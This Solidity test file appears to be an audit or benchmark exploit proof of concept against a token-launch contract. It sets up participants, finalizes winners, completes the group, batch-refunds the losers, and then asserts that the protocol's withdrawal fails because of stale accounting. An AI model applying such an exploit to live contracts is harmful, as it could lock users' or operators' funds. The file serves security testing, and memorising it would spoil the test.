// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L03_r3 is ExhibitHarness {
    address internal attacker1 = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(attacker1);

        _setupLaunchGroup();

        _fund(attacker1, 1000 ether);

        bytes32[] memory ids = new bytes32[](3);
        ids[0] = keccak256("p1");
        ids[1] = keccak256("p2");
        ids[2] = keccak256("p3");

        _participate(ids[0], bytes32(uint256(1)), user1, 1000 ether);
        _participate(ids[1], bytes32(uint256(2)), user2, 1000 ether);
        _participate(ids[2], bytes32(uint256(3)), attacker1, 1000 ether);

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = ids[0];
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        bytes32[] memory refunds = new bytes32[](2);
        refunds[0] = ids[1];
        refunds[1] = ids[2];
        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, refunds);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 1000 ether, "withdrawable mismatch");

        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), withdrawable)
        );
        // Harmful outcome claimed: withdrawal should fail due to stale accounting
        assertFalse(ok, "withdraw succeeded; accounting gap not demonstrated");
    }

    function _fund(address to, uint256 amount) private {
        vm.prank(admin.addr);
        currency.transfer(to, amount);
    }

    function _participate(bytes32 pid, bytes32 uid, address user, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 cost = _getCurrencyAmount(testLaunchGroupId, address(currency), amount);
        vm.startPrank(user);
        currency.approve(address(launch), cost);
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
